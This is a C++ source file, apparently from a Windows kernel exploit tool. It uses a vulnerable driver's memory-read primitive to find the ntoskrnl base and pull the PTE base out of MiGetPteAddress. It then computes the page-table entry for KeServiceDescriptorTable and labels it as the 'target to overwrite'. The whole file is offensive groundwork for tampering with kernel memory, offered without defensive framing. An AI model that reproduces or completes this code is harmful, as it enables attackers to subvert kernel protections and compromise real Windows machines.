#include "remap.h"

UINT64 getpteaddr(UINT64 virtualAddress, UINT64 pteBase) {


    //basically doing assembly. heres what it looks like;
    /*u nt+4376c0
nt!MiGetPteAddress:
fffff806`d13276c0 48c1e909        shr     rcx,9
fffff806`d13276c4 48b8f8ffffff7f000000 mov rax,7FFFFFFFF8h
fffff806`d13276ce 4823c8          and     rcx,rax
fffff806`d13276d1 48b80000000000fcffff mov rax,0FFFFFC0000000000h
fffff806`d13276db 4803c1          add     rax,rcx
fffff806`d13276de c3              ret*/

    // shr rcx, 9
    UINT64 pteOffset = virtualAddress >> 9;

    //  and rcx, rax (7FFFFFFFF8h)
    pteOffset &= 0x7FFFFFFFF8;

    // add rax, rcx
    return pteBase + pteOffset;
}

UINT64 getbase(VulnerableDriver& driver, const kerneloffsets& offsets) {
    UINT64 ntobase = getntoskrnlbase(driver, offsets);

    UINT64 miGetPteAddr = ntobase + offsets.MiGetPteAddress;

    UINT64 pte_base = 0;
    driver.Read(&pte_base, miGetPteAddr + 0x13, 0x8);

    printf("[+] dynamic ptebase: 0x%016llx\n", pte_base);
    return pte_base;
}

void remap(VulnerableDriver& driver, const kerneloffsets& offsets) {
    UINT64 ntobase = getntoskrnlbase(driver, offsets);
    UINT64 kesdt = ntobase + offsets.KeServiceDescriptorTable;

    UINT64 ptebase = getbase(driver, offsets);
    UINT64 target = getpteaddr(kesdt, ptebase);

    printf("target to overwrite: %016llx", target);

}